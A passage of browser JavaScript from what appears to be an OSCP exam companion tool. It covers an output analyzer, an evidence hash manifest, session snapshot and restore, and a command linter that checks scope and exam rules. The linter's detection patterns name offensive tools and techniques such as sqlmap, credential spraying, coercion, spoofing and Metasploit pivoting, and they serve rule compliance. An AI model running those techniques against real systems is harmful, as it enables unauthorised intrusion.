 const s=$('#analyzerTarget');if(!s)return;s.innerHTML=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('')||'<option value="">No targets</option>';s.value=activeTargetId||targets[0]?.id||'';
}
$('#analyzeOutput').onclick=()=>{if(!$('#analyzerInput').value.trim()){toast('Paste tool output first, then analyze.');return}analyzerDetections=analyzeText($('#analyzerInput').value);renderAnalyzer()};
$('#clearAnalyzer').onclick=()=>{$('#analyzerInput').value='';analyzerDetections=[];renderAnalyzer()};
$('#analyzerTarget').onchange=e=>setActiveTarget(e.target.value);
$('#applyAllDetections').onclick=()=>{
 const t=targets.find(x=>x.id===$('#analyzerTarget').value)||activeTarget();if(!t){alert('Add/select a target first.');return}
 const selected=analyzerDetections.filter(d=>d.selected&&!d.skipApply);let added=0;
 selected.forEach(d=>{
   if(d.signal&&!hasSignal(t,d.signal))t.signals.push(d.signal);
   if(d.status==='privesc'){t.status.privesc=true;t.stage='evidence';t.confidence='exploited'}
   if(!t.findings.some(f=>f.title===d.title)){t.findings.push({title:d.title,tag:d.tag,confidence:d.confidence,created:Date.now(),source:'output-analyzer'});added++}
 });
 if(selected.length){logEvent(t,'analysis',`Output Analyzer applied ${selected.length} detection(s): ${selected.map(x=>x.title).join('; ')}`);saveTargets();renderWorkspace();renderAnalyzer();toast(`Applied ${selected.length} detection(s), ${added} new finding(s)`)};
};

/* Evidence list: metadata + hash only */
function saveVault(){safeStoreSet(STORE+'evidenceVault',JSON.stringify(evidenceVault));v9Dirty=true;renderVault();renderReportEvidenceManifest();renderSessionHealth()}
function bytes(n){if(n<1024)return n+' B';if(n<1048576)return(n/1024).toFixed(1)+' KB';return(n/1048576).toFixed(1)+' MB'}
function hex(buf){return[...new Uint8Array(buf)].map(b=>b.toString(16).padStart(2,'0')).join('')}
async function hashFile(file){return hex(await crypto.subtle.digest('SHA-256',await file.arrayBuffer()))}
async function addVaultFiles(files){
 const targetId=$('#vaultTarget').value||activeTargetId,kind=$('#vaultKind').value,note=$('#vaultNote').value.trim();
 for(const file of files){
  try{
   if(file.size>50*1024*1024){toast('Skipped '+file.name+' — over 50 MB, too large to hash in-browser');continue}
   const sha=await hashFile(file);
   const existing=evidenceVault.find(x=>x.sha256===sha&&x.targetId===targetId);
   if(existing){toast(`Already registered: ${file.name} — registered ${new Date(existing.addedAt).toLocaleString()}`);document.getElementById('vault-'+existing.id)?.scrollIntoView({block:'center'});continue}
   /* #858: same name, different bytes — two exports of one name need a choice. */
   if(evidenceVault.some(x=>x.name===file.name&&x.targetId===targetId&&x.sha256!==sha))toast(`Same name, different bytes: ${file.name} — which export is current?`);
   evidenceVault.push({id:crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random(),targetId,kind,note,name:file.name,size:file.size,type:file.type||'',lastModified:file.lastModified||0,sha256:sha,addedAt:Date.now(),ipVisible:false,proofVisible:false,originalLocation:false});
   const t=targets.find(x=>x.id===targetId);if(t)logEvent(t,'evidence',`Evidence registered: ${file.name} (${kind})`);
  }catch(e){toast(`Hash failed: ${file.name}`)}
 }
 saveTargets();saveVault();
}
function renderVaultSelectors(){
 const opts=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');['vaultTarget'].forEach(id=>{const s=$('#'+id);if(s){s.innerHTML=opts||'<option value="">No targets</option>';s.value=activeTargetId||targets[0]?.id||''}});
}
function renderVault(){
 const body=$('#vaultBody'),stats=$('#vaultStats');if(!body||!stats)return;
 /* #533: the vault is a manifest, not a backup — say so where files are
    registered, so a restore on a new machine is never mistaken for one. */
 let warn=$('#vaultManifestWarning');
 if(!warn){
  warn=document.createElement('div');warn.id='vaultManifestWarning';warn.className='tiny';
  warn.style.cssText='margin:8px 0;padding:8px;border:1px solid var(--warn,#a80);border-radius:8px';
  warn.textContent='Manifest only — the vault stores filename, metadata and SHA-256, never the file bytes. Registered files stay in this browser; a session export/restore does not move them. Keep the originals.';
  stats.before(warn);
 }
 const targetId=$('#vaultTarget')?.value||activeTargetId;const items=evidenceVault.filter(x=>!targetId||x.targetId===targetId);
 /* #859: banked rows lock their kind to the bank record. */
 let bankedNames=new Set();try{bankedNames=new Set(Object.values(safeStoredJSON(STORE+'bankChecklist',{})).filter(r=>r.screenshot&&r.submittedMatch!=='mismatch').map(r=>String(r.screenshot).toLowerCase()))}catch(_){}
 /* R2-953: rows banked without ever running the diff carry an "unverified
    diff" marker — their flags were never proven against shell output. */
 let unverifiedDiffNames=new Set();try{unverifiedDiffNames=new Set(Object.values(safeStoredJSON(STORE+'bankChecklist',{})).filter(r=>r.screenshot&&!r.submittedMatch).map(r=>String(r.screenshot).toLowerCase()))}catch(_){}
 stats.innerHTML=`<div class="health"><div class="healthBox"><div class="healthNum">${evidenceVault.length}</div><div class="tiny">total files</div></div><div class="healthBox"><div class="healthNum">${items.length}</div><div class="tiny">selected target</div></div><div class="healthBox"><div class="healthNum">${items.filter(x=>x.kind==='local-proof'||x.kind==='proof').length}</div><div class="tiny">proof-class</div></div><div class="healthBox"><div class="healthNum">${bytes(items.reduce((n,x)=>n+x.size,0))}</div><div class="tiny">manifest total (files stay on disk)</div></div></div>`;
 body.innerHTML=items.length?items.map(e=>{const locked=bankedNames.has(String(e.name||'').toLowerCase());const unverifiedDiff=unverifiedDiffNames.has(String(e.name||'').toLowerCase());return`<tr id="vault-${esc(e.id)}"><td><b>${esc(e.name)}</b><div class="tiny">${new Date(e.addedAt).toLocaleString()}</div>${unverifiedDiff?'<div class="tiny">⚠ diff not run — flags unverified</div>':''}</td><td>${esc(targetLabel(targets.find(t=>t.id===e.targetId)))}</td><td><select class="vaultKindEdit" data-eid="${esc(e.id)}" ${locked?'disabled title="Banked — kind locked to match the bank record"':''}>${['enumeration','foothold','local-proof','privesc','proof','pivot','report','other'].map(k=>`<option ${k===e.kind?'selected':''}>${k}</option>`).join('')}</select></td><td>${bytes(e.size)}</td><td class="hash" title="Click to copy full SHA-256" data-hash="${e.sha256}" style="cursor:pointer">${e.sha256.slice(0,18)}…</td><td><input class="vaultFlag" data-k="ipVisible" data-eid="${esc(e.id)}" type="checkbox" aria-label="IP visible for ${esc(e.name)}" ${e.ipVisible?'checked':''}></td><td><input class="vaultFlag" data-k="proofVisible" data-eid="${esc(e.id)}" type="checkbox" aria-label="Proof visible for ${esc(e.name)}" ${e.proofVisible?'checked':''}></td><td><input class="vaultFlag" data-k="originalLocation" data-eid="${esc(e.id)}" type="checkbox" aria-label="Original location for ${esc(e.name)}" ${e.originalLocation?'checked':''}></td><td><input class="vaultNoteEdit" data-eid="${esc(e.id)}" value="${esc(e.note||'')}" placeholder="note"></td><td><button class="btn bad vaultDel" data-eid="${esc(e.id)}">×</button></td></tr>`}).join(''):'<tr><td colspan="10" class="muted">No evidence registered for this target.</td></tr>';
 $$('.hash[data-hash]').forEach(x=>x.onclick=async()=>{const ok=await copyText(x.dataset.hash);setCopyStatus(x.closest('table')||x,ok,'SHA-256 copied','Copy blocked — select the hash manually');toast(ok?'SHA-256 copied':'Copy blocked — select the hash manually')}); /* #976 */
 $$('.vaultFlag').forEach(x=>x.onchange=()=>{const e=evidenceVault.find(y=>y.id===x.dataset.eid);e[x.dataset.k]=x.checked;saveVault()});
 $$('.vaultKindEdit').forEach(x=>x.onchange=()=>{const e=evidenceVault.find(y=>y.id===x.dataset.eid);e.kind=x.value;saveVault()});
 $$('.vaultNoteEdit').forEach(x=>x.onchange=()=>{const e=evidenceVault.find(y=>y.id===x.dataset.eid);e.note=x.value;saveVault()});
 $$('.vaultDel').forEach(x=>x.onclick=()=>{if(confirm('Remove this manifest entry? The original file on disk is not touched.')){evidenceVault=evidenceVault.filter(y=>y.id!==x.dataset.eid);saveVault()}});
}
$('#vaultTarget').onchange=()=>renderVault();
$('#vaultFiles').onchange=e=>addVaultFiles([...e.target.files]);
const vaultDrop=$('#vaultDrop');['dragenter','dragover'].forEach(ev=>vaultDrop.addEventListener(ev,e=>{e.preventDefault();vaultDrop.classList.add('drag')}));['dragleave','drop'].forEach(ev=>vaultDrop.addEventListener(ev,e=>{e.preventDefault();vaultDrop.classList.remove('drag')}));vaultDrop.addEventListener('drop',e=>addVaultFiles([...e.dataTransfer.files]));
function vaultManifestMarkdown(targetId=''){
 const items=evidenceVault.filter(x=>!targetId||x.targetId===targetId);
 let bank={};try{bank=safeStoredJSON(STORE+'bankChecklist',{})}catch(_){}
 const bankByShot={};for(const r of Object.values(bank))if(r.screenshot)bankByShot[String(r.screenshot).toLowerCase()]=r;
 const bankBySha={};for(const r of Object.values(bank))if(r.vaultSha256)bankBySha[String(r.vaultSha256).toLowerCase()]=r; /* #911: match by hash when the file was renamed after banking */
 return `# OSCP Evidence Manifest\n\nGenerated: ${new Date().toISOString()}\n\n`+items.map(e=>{const byName=bankByShot[String(e.name||'').toLowerCase()],b=byName||bankBySha[String(e.sha256||'').toLowerCase()],bySha=!byName&&!!b;const banked=b&&b.submittedMatch!=='mismatch';/* R2-859: flag an evidence kind that disagrees with the bank flag type. The mapping is conservative — only the two exact pairs are checked (local/ad-local → local-proof, proof/ad-proof → proof); ad-dc has no evidence kind and is never flagged. */const kindForFlag={'local':'local-proof','ad-local':'local-proof','proof':'proof','ad-proof':'proof'};const expectKind=b?kindForFlag[b.flagType]:null;const kindMismatch=banked&&expectKind&&e.kind!==expectKind;const diffNote=banked&&!b.submittedMatch?' (diff not run — flags unverified)':'';return `## ${e.name}\n- Target: ${targetLabel(targets.find(t=>t.id===e.targetId))}\n- Kind: ${e.kind}\n- Size: ${e.size} bytes\n- SHA-256: \`${e.sha256}\`\n- IP visible confirmed: ${e.ipVisible?'yes':'no'}\n- Proof visible confirmed: ${e.proofVisible?'yes':'no'}\n- Original-location context confirmed: ${e.originalLocation?'yes':'no'}\n- Banked as: ${banked?(b.flagType||'unknown')+' — '+(b.points??0)+' pt'+((b.points??0)===1?'':'s')+(bySha?' (renamed since banking — was '+b.screenshot+')':'')+diffNote:(b?'MISMATCH — re-verify (submitted value did not match shell output)':'not banked')}${kindMismatch?'\n- Kind check: ⚠ MISMATCH — evidence kind \''+e.kind+'\' but banked as \''+b.flagType+'\' — re-check before submitting':''}\n- Note: ${e.note||''}\n`}).join('\n');
}
$('#exportVaultManifest').onclick=()=>downloadText('OSCP-evidence-manifest.md',vaultManifestMarkdown(),'text/markdown');

function reportEvidenceHTML(t){
 const items=evidenceVault.filter(e=>e.targetId===t?.id);if(!items.length)return'<div class="muted">No evidence files registered for this target.</div>';
 return items.map(e=>`<div class="favorite"><div><b>${esc(e.name)}</b><div class="tiny">${esc(e.kind)} · SHA-256 ${esc(e.sha256.slice(0,16))}…</div></div><div>${e.ipVisible?'<span class="evidenceBadge ok">IP ✓</span>':'<span class="evidenceBadge miss">IP ?</span>'} ${e.proofVisible?'<span class="evidenceBadge ok">proof ✓</span>':'<span class="evidenceBadge miss">proof ?</span>'}</div></div>`).join('');
}
function renderReportEvidenceManifest(){const root=$('#reportEvidenceManifest'),t=activeTarget();if(root)root.innerHTML=reportEvidenceHTML(t)}
const v9ReportMarkdownBase=reportMarkdown;
reportMarkdown=function(t){
 const base=v9ReportMarkdownBase(t),items=evidenceVault.filter(e=>e.targetId===t.id);
 if(!items.length)return base;
 return base+`\n\n## Evidence File Manifest\n\n${items.map(e=>`- **${e.name}** — ${e.kind} — SHA-256 \`${e.sha256}\` — IP visible: ${e.ipVisible?'yes':'no'} — proof visible: ${e.proofVisible?'yes':'no'} — note: ${e.note||''}`).join('\n')}\n`;
}
const v9RenderReportBase=renderReport;
renderReport=function(){v9RenderReportBase();renderReportEvidenceManifest()};

/* Session payload extension + restore */
const v9SessionPayloadBase=sessionPayload;
sessionPayload=function(includeSecrets=false){
 boardConfig={...boardConfig};const o=v9SessionPayloadBase(includeSecrets);o.app='OSCP-V9';o.version=9;o.boardConfig=boardConfig;o.evidenceVault=evidenceVault;return o;
}
function clearSessionSecretsForRestore(){sessionSecrets={};sessionCredentialSecrets={};sessionOnlyTargetIds.clear();sessionOnlyCredIds.clear()}
function restoreV9Payload(o){
 if(!o||!Array.isArray(o.targets))throw new Error('targets missing');
 targets=o.targets.map(t=>upgradeV8Target(upgradeTarget(t)));
 credentials=Array.isArray(o.credentials)?o.credentials.map(c=>({...c,checks:c.checks||{}})):[];
 favorites=Array.isArray(o.favorites)?o.favorites:[];
 evidenceVault=Array.isArray(o.evidenceVault)?o.evidenceVault:[];
 boardConfig=o.boardConfig||{rawPlanningTarget:null};
 settings={...defaultSettings,...(o.settings||{}),PASSWORD:o.settings?.PASSWORD||''};safeStoreSet(STORE+'settings',JSON.stringify(settings));
 preflightData=o.preflight||null;
 activeTargetId=o.activeTargetId&&targets.some(t=>t.id===o.activeTargetId)?o.activeTargetId:(targets[0]?.id||'');
 // A restore is a state replacement, not a merge. Clear session-only secret maps first
 // so secret-free snapshots/imports cannot inherit stale credentials from old IDs.
 clearSessionSecretsForRestore();
 /* #1000: a successful restore must delete what the payload does not carry
   (timers, strategy progress, rule lock, nav) — else restore is a merge. */
 const nonPayloadKeys=['stuckTimer','evidenceTimer','evidenceTimerLog','windowsStrategy','adFastPath','adEdgePlanner','credentialRoute','rubeusRoute','accessLadder','linuxStrategy','adWinningSteps','examRuleLock','view_scrolls','last_view','guardConfig','expertPrefs','freshness','preExam','autosnapshots'];
 /* 'settings' is NOT in this list: it is written from the payload/defaults
    two statements above, and verifyPersistence requires the key whenever
    the live settings are non-empty — deleting it made every restore fail
    verification ("persistence verification failed for settings") and the
    rollback fail too (import-safety browser smoke, file mode). */
 for(const k of nonPayloadKeys)safeStoreRemove(STORE+k);
 try{if(window.OSCP_STUCK_RESET?.reset)window.OSCP_STUCK_RESET.reset()}catch(e){}
 /* #513/#526/#527: payload-carried state is restored, not cleared. */
 if(o.lastExamStart)safeStoreSet(STORE+'lastExamStart',JSON.stringify(o.lastExamStart));else safeStoreRemove(STORE+'lastExamStart');
 if(o.credTested&&typeof o.credTested==='object')safeStoreSet(STORE+'credTested',JSON.stringify(o.credTested));else safeStoreRemove(STORE+'credTested');
 if(o.bankChecklist&&typeof o.bankChecklist==='object')safeStoreSet(STORE+'bankChecklist',JSON.stringify(o.bankChecklist));else safeStoreRemove(STORE+'bankChecklist');
 if(Array.isArray(o.stuckLog))safeStoreSet(STORE+'stuckLog',JSON.stringify(o.stuckLog));else safeStoreRemove(STORE+'stuckLog');
 /* #514: `oscp:` keys the payload does not carry are deleted (tab-claim
   excluded — live multi-tab coordination, not user state). */
 if(o.oscpColon&&typeof o.oscpColon==='object'){
  try{
   for(let i=localStorage.length-1;i>=0;i--){const k=localStorage.key(i);if(k&&k.startsWith('oscp:')&&k!=='oscp:tab-claim:v34'&&!(k in o.oscpColon))safeStoreRemove(k)}
   for(const [k,v] of Object.entries(o.oscpColon))safeStoreSet(k,String(v));
  }catch(e){}
 }
 
 targets.forEach(t=>{if(t.creds)sessionSecrets[t.id]=t.creds;if(!persistSecrets)t.creds=''});
 credentials.forEach(c=>{if(c.secret)sessionCredentialSecrets[c.id]=c.secret;if(!persistSecrets)c.secret=''});
 safeStoreSet(STORE+'boardConfig',JSON.stringify(boardConfig));
 saveTargets();saveOps();saveVault();renderSettings();renderPlaceholders();prepareCode();renderAllV9();
}
/* Normal session import is validated before mutation and restored through the current restore chain. */

/* Session import size guard. Encrypted Session Backup removed 13 Dec 2026 at the
   user's request ("itni koi sensitive cheez nhi hai ki mai encrypt kar k rakhu");
   the plain secret-free session export/import above remains. */
const MAX_IMPORT_FILE_BYTES=50_000_000;
const MAX_TEXT_INTAKE_CHARS=10_000_000;
function assertImportFileSize(file,label='backup'){
 if(!file||!Number.isFinite(+file.size))return true;
 if(+file.size>MAX_IMPORT_FILE_BYTES)throw new Error(`${label} is too large (${Math.ceil(+file.size/1_000_000)} MB). Refuse files over ${MAX_IMPORT_FILE_BYTES/1_000_000} MB to protect this offline console.`);
 return true;
}

/* Secret-free autosnapshots */
function snapshotPayload(){
 const o=sessionPayload(false);o.preflight=null;return o;
}
function snapshotNow(reason='manual'){
 try{
  const snap={id:Date.now()+'-'+Math.random().toString(16).slice(2),at:Date.now(),reason,kind:/^before/.test(String(reason||''))?'safety':'routine',payload:snapshotPayload()};
  const isPre=s=>/^before/.test(String(s?.reason||''));
  const dropOldest=n=>{let i=n.length-1;for(let j=n.length-1;j>=0;j--){if(!isPre(n[j])){i=j;break}}return n.splice(i,1)[0]};
  let next=[snap,...autosnapshots];const dropped=[];
  while(next.length>8)dropped.push(dropOldest(next));
  let saved=false;while(next.length&&!saved){saved=safeStoreSet(STORE+'autosnapshots',JSON.stringify(next));if(!saved)dropped.push(dropOldest(next))}if(!saved)throw new Error('storage write failed');autosnapshots=next;lastSnapshotAt=snap.at;safeStoreSet(STORE+'lastSnapshotAt',String(lastSnapshotAt));v9Dirty=false;renderSnapshots();if(dropped.length)toast('Restore point saved; dropped oldest snapshot'+(dropped.length===1?'':'s')+': '+dropped.map(s=>s.reason+' @ '+new Date(s.at).toLocaleTimeString()).join('; '));return snap;
 }catch(e){toast('Autosnapshot failed — browser storage may be full');return false}
}
function renderSnapshots(){
 const root=$('#snapshotList');if(!root)return;root.innerHTML=autosnapshots.length?autosnapshots.map(s=>`<div class="snapshot"><div class="row" style="justify-content:space-between"><div><div class="snapshotTitle">${new Date(s.at).toLocaleString()}</div><div class="snapshotMeta">${esc(s.reason)} · ${(s.payload.targets||[]).length} targets · ${(s.payload.credentials||[]).length} credentials · dedicated secrets excluded</div></div><div><button class="btn snapRestore" data-sid="${esc(s.id)}">Restore</button><button class="btn bad snapDelete" data-sid="${esc(s.id)}" title="Delete recovery snapshot">Delete</button></div></div></div>`).join(''):'<div class="muted">No autosnapshots yet.</div>';
 $$('.snapRestore').forEach(b=>b.onclick=()=>{const s=autosnapshots.find(x=>x.id===b.dataset.sid);if(s&&confirm('Restore this secret-field-free snapshot? Current state will be replaced.')){try{const pre=snapshotNow('before snapshot restore');if(pre===false){alert('Could not save your current state — restore aborted, nothing changed.');return}assertRestorableBackup(s.payload);restoreV9Payload(s.payload);toast('Snapshot restored')}catch(err){alert('Snapshot is bad — restore blocked: '+err.message)}}});
 $$('.snapDelete').forEach(b=>b.onclick=()=>{const s=autosnapshots.find(x=>x.id===b.dataset.sid);if(!s||!confirm('Delete this recovery snapshot? This cannot be undone.'))return;autosnapshots=autosnapshots.filter(x=>x.id!==b.dataset.sid);safeStoreSet(STORE+'autosnapshots',JSON.stringify(autosnapshots));renderSnapshots();});
}
$('#manualSnapshot').onclick=()=>{snapshotNow('manual');toast('Restore point created')};

/* Mark dirty when V9 state changes without snapshotting every keystroke. */
const v9SaveTargetsBase=saveTargets;
saveTargets=function(){v9SaveTargetsBase();v9Dirty=true};
const v9SaveOpsBase=saveOps;
saveOps=function(){v9SaveOpsBase();v9Dirty=true};

setInterval(()=>{if(v9Dirty&&Date.now()-lastSnapshotAt>5*60*1000)snapshotNow('5-minute autosave')},60*1000);
document.addEventListener('visibilitychange',()=>{if(document.visibilityState==='hidden'&&v9Dirty&&Date.now()-lastSnapshotAt>2*60*1000)snapshotNow('page hidden')});
window.addEventListener('beforeunload',()=>{if(v9Dirty&&Date.now()-lastSnapshotAt>2*60*1000)snapshotNow('before unload')});

/* Session health */
function sessionHealthData(){
 const ids=new Set(targets.map(t=>t.id)),dupeTargets=targets.length-ids.size,orphCred=credentials.filter(c=>c.sourceTarget&&!ids.has(c.sourceTarget)).length,orphEv=evidenceVault.filter(e=>e.targetId&&!ids.has(e.targetId)).length,noIp=targets.filter(t=>!t.ip).length;
 return {dupeTargets,orphCred,orphEv,noIp};
}
function renderSessionHealth(){
 const root=$('#sessionHealth');if(!root)return;const h=sessionHealthData(),issues=h.dupeTargets+h.orphCred+h.orphEv+h.noIp;
 root.innerHTML=`<div class="healthBox"><div class="healthNum">${targets.length}</div><div class="tiny">targets</div></div><div class="healthBox"><div class="healthNum">${credentials.length}</div><div class="tiny">credential records</div></div><div class="healthBox"><div class="healthNum">${evidenceVault.length}</div><div class="tiny">evidence manifest entries</div></div><div class="healthBox"><div class="healthNum">${issues}</div><div class="tiny">data-health issue(s)</div></div>`;
 if(issues)root.innerHTML+=`<div class="opsSpan12 muted">Issues: duplicate target IDs ${h.dupeTargets}; orphan credentials ${h.orphCred}; orphan evidence ${h.orphEv}; targets without IP ${h.noIp}.</div>`;
}

/* R2 #476 (3 Dec 2026): the v8 → v9 legacy migration block was deleted —
   state-migration.js runs first and already migrates v8 state to v16. */

function renderAllV9(){
 renderAllV8();renderAnalyzerTarget();renderAnalyzer();renderVaultSelectors();renderVault();renderReportEvidenceManifest();renderSnapshots();renderSessionHealth();
}
const v9SwitchView=switchView;
switchView=function(id){v9SwitchView(id);if(id==='analyzerView'){renderAnalyzerTarget();renderAnalyzer()}if(id==='vaultView'){renderVaultSelectors();renderVault()}if(id==='sessionView'){renderSnapshots();renderSessionHealth()}};

/* ===== V10 Scope Guard / Command Journal ===== */
window.__OSCP_CORE_STAGE__='v10';
let guardConfig=safeStoredRecord(STORE+'guardConfig',{entries:[],requireScope:true,checkPlaceholders:true,lhost:'',msfTargetId:''});
function normalizeGuardConfig(v){v=plainRecord(v)?v:{};return{entries:Array.isArray(v.entries)?v.entries.map(x=>String(x??'').trim()).filter(Boolean):[],requireScope:v.requireScope!==false,checkPlaceholders:v.checkPlaceholders!==false,lhost:typeof v.lhost==='string'?v.lhost:'',msfTargetId:typeof v.msfTargetId==='string'?v.msfTargetId:''}}
guardConfig=normalizeGuardConfig(guardConfig);
let journalPreview=[];const RULE_VERIFIED_DATE='2026-09-23';
function upgradeV10Target(t){t=upgradeV8Target(upgradeTarget(t));t.journal=Array.isArray(t.journal)?t.journal:[];return t}targets=targets.map(upgradeV10Target);const v10NewTargetBase=newTarget;newTarget=function(){return upgradeV10Target(v10NewTargetBase())};

/* R2 #476 (3 Dec 2026): the v9 → v10 legacy migration block was deleted —
   state-migration.js runs first and already migrates v9 state to v16. */

function parseIPv4(s){const a=s.split('.').map(Number);return a.length===4&&a.every(x=>Number.isInteger(x)&&x>=0&&x<=255)?a:null}function ipToInt(ip){const a=parseIPv4(ip);if(!a)return null;return (((a[0]<<24)>>>0)+(a[1]<<16)+(a[2]<<8)+a[3])>>>0}function ipInCidr(ip,cidr){const [base,bitsRaw]=cidr.split('/'),bits=+bitsRaw;if(!parseIPv4(ip)||!parseIPv4(base)||!Number.isInteger(bits)||bits<0||bits>32)return false;const mask=bits===0?0:(0xffffffff<<(32-bits))>>>0;return((ipToInt(ip)&mask)>>>0)===((ipToInt(base)&mask)>>>0)}
function normalizeScopeEntry(x){return String(x??'').trim().toLowerCase()}
function normalizedScope(){return(Array.isArray(guardConfig?.entries)?guardConfig.entries:[]).map(normalizeScopeEntry).filter(Boolean)}
function scopeEntryMatches(host){host=(host||'').replace(/^\[|\]$/g,'').toLowerCase();if(!host)return true;return normalizedScope().some(e=>{const x=e.toLowerCase();if(x.includes('/')&&parseIPv4(host))return ipInCidr(host,x);if(x===host)return true;if(x.startsWith('*.')&&host.endsWith(x.slice(1)))return true;return false})}
function isLocalCommandAddress(host){host=String(host||'').replace(/^\[|\]$/g,'').toLowerCase();if(!host)return false;if(['0.0.0.0','::','::1','localhost','240.0.0.1'].includes(host))return true;const ip=parseIPv4(host);return !!(ip&&ip[0]===127)}
function hostInScope(host){host=(host||'').replace(/^\[|\]$/g,'').toLowerCase();if(!host||scopeEntryMatches(host))return true;const alias=targets.find(t=>String(t?.host||'').trim().toLowerCase()===host);return !!(alias?.ip&&scopeEntryMatches(String(alias.ip).trim()))}
function extractCommandHosts(cmd){const ips=[...cmd.matchAll(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g)].map(m=>m[0]).filter(parseIPv4),urls=[...cmd.matchAll(/https?:\/\/([^\/:\s'\"]+)/gi)].map(m=>m[1]),ssh=[...cmd.matchAll(/\b(?:ssh|scp|sftp)\s+(?:-[^\s]+\s+)*(?:[^@\s]+@)?([a-z0-9._-]+\.[a-z0-9._-]+|(?:\d{1,3}\.){3}\d{1,3})/gi)].map(m=>m[1]);return[...new Set([...ips,...urls,...ssh])]}
function unresolvedTokens(cmd){const pats=[/\$TARGET\b/gi,/\$IP\b/gi,/\$RHOST\b/gi,/\$LHOST\b/gi,/\$LPORT\b/gi,/\$TARGET_URL\b/gi,/\$LDAP_URI\b/gi,/\$MSSQL_TARGET\b/gi,/\$SSH_TARGET\b/gi,/\$IMPACKET_TARGET\b/gi,/\$DOMAIN\b/gi,/\$DC_IP\b/gi,/\$BASE_DN\b/gi,/\$DC\b/gi,/\$AUTH_USER\b/gi,/\$AUTH_PASS\b/gi,/\$TARGET_HOST\b/gi,/\$EDGE_TARGET\b/gi,/\$CONTROLLED_PRINCIPAL\b/gi,/\$CONTROLLED_COMPUTER\b/gi,/\$SCOPE_CIDR\b/gi,/\$USER\b/gi,/<OPEN_PORTS>/gi,/<TARGET>/gi,/<IP>/gi,/\{U\}/g,/\{P\}/g,/DC=domain,DC=local/gi,/\bdomain\.local\b/gi,/\bLHOST\b(?!\s*=)/g,/\bLPORT\b(?!\s*=)/g];const out=[];pats.forEach(r=>{const m=cmd.match(r);if(m)out.push(...m)});return[...new Set(out)]}
function explicitLhosts(cmd){const out=[];for(const m of cmd.matchAll(/\bLHOST\s*=\s*((?:\d{1,3}\.){3}\d{1,3})/gi))out.push(m[1]);return[...new Set(out)].filter(parseIPv4)}
function lintCommand(cmd){const issues=[],add=(sev,title,why,code)=>issues.push({sev,title,why,code}),low=cmd.toLowerCase(),hosts=extractCommandHosts(cmd);if(guardConfig.checkPlaceholders){const toks=unresolvedTokens(cmd);if(toks.length)add('block','Unresolved placeholder(s)',toks.join(', ')+' still appear in the command.','placeholder')}if(guardConfig.requireScope&&normalizedScope().length){const outside=hosts.filter(h=>h!==guardConfig.lhost&&!isLocalCommandAddress(h)&&!hostInScope(h));if(outside.length)add('block','Explicit destination outside configured scope',outside.join(', '),'scope')}if(guardConfig.lhost){const ls=explicitLhosts(cmd).filter(x=>x!==guardConfig.lhost);if(ls.length)add('warn','LHOST differs from configured callback',`Configured ${guardConfig.lhost}; command contains ${ls.join(', ')}.`,'lhost')}
 if(/\bsqlmap\b|\bsqlninja\b/.test(low))add('block','Automatic exploitation tool detected','Current OSCP+ guide explicitly prohibits SQLmap/SQLninja-style automatic exploitation.','rule-auto');
 if(/\b(nessus|openvas|nexpose|core impact|saint)\b/.test(low))add('block','Mass vulnerability scanner detected','Current OSCP+ guide prohibits mass vulnerability scanners.','rule-scan');
 if(/\b(chatgpt|deepseek|gemini|ollama|openai\s+api|llm\s+chat)\b/.test(low))add('block','AI/LLM usage reference detected','AI/LLM chatbots are prohibited during the exam and reporting phase.','rule-ai');
 if(/\bresponder\b/.test(low))add('warn','Responder is rule-sensitive','Responder is an allowed example, but poisoning/spoofing is prohibited. Verify this invocation does not perform those actions.','rule-responder'); if(/\bkerbrute\b/.test(low))add('warn','Kerbrute is lockout-sensitive','Validate only an evidence-derived user/password hypothesis after reviewing account lockout policy; avoid uncontrolled spraying.','rule-kerbrute');
 if(/\b(?:hydra|medusa)\b/.test(low))add('warn','Online guessing is lockout-sensitive','Use only a small evidence-derived shortlist after reviewing lockout/rate-limit behavior; stop on instability or unexpected failures.','rule-online-guess');
 if(/\b(?:nxc|netexec|crackmapexec)\b[^\n]*(?:-u|--username)\s+(?:users?\.txt|\$USERS)\b[^\n]*(?:-p|--password)\s+(?:passwords?\.txt|\$SHORTLIST|\$PASS(?:WORDS)?)\b/i.test(cmd)||/\bkerbrute\b[^\n]*(?:passwordspray|bruteuser|bruteforce)\b/i.test(cmd))add('warn','Credential spraying/list auth detected','Use only an evidence-derived tiny set after checking lockout/rate-limit behavior. Prefer recovered credential reuse and one-host validation first.','rule-spray');
 if(/\b(?:coercer|petitpotam)\b/.test(low))add('warn','Coercion/relay workflow is rule-sensitive','Use only for an exact hypothesis after reviewing the current exam rules; never combine it with prohibited spoofing/poisoning.','rule-coercion');
 if(/\b(nuclei)\b/.test(low))add('warn','Scanner automation is rule-sensitive','OffSec prohibits mass vulnerability scanners and automatic exploitation. Verify this exact use is manual/non-prohibited under the current guide.','rule-nuclei');
 if(/\b(burp\s*pro|burpsuite[_ -]?pro|metasploit\s+pro|cobalt\s*strike)\b/.test(low))add('block','Commercial offensive tooling reference detected','Current OSCP+ restrictions prohibit covered commercial offensive tools/services.','rule-commercial');
 if(/\b(arpspoof|dnsspoof|ettercap)\b|\b(?:arp|dns|nbns|ip)\s+spoof/.test(low))add('block','Spoofing/poisoning pattern detected','IP/ARP/DNS/NBNS spoofing is prohibited by the current guide.','rule-spoof');
 const msfRestricted=/\bmsfconsole\b|\bmeterpreter\b|\buse\s+(?:exploit|auxiliary|post)\//.test(low),msfPivot=/\b(?:autoroute|socks_proxy|portfwd)\b|\broute\s+add\b/.test(low)&&/\b(?:meterpreter|msfconsole|use\s+)\b/.test(low);if(msfPivot)add('block','Metasploit pivoting pattern detected','Current OSCP+ FAQ says Metasploit cannot be used for pivoting.','rule-msf-pivot');if(msfRestricted){const selected=targets.find(t=>t.id===guardConfig.msfTargetId);if(!selected)add('warn','Restricted Metasploit functionality without selected target','Configure the one target committed for restricted Metasploit/Meterpreter usage.','rule-msf-target');else{const bad=hosts.filter(parseIPv4).filter(ip=>ip!==selected.ip&&ip!==guardConfig.lhost);if(bad.length)add('block','Restricted Metasploit command references a different target',`Selected target ${selected.ip||targetLabel(selected)}; command references ${bad.join(', ')}.`,'rule-msf-target');else add('info','Restricted Metasploit target configured',`Selected target: ${selected.ip||targetLabel(selected)}. The current guide notes that use of check commits the selected target.`,'rule-msf-info')}}if(!issues.length)add('good','No configured guard issue detected','This is deterministic linting only; still verify scope, 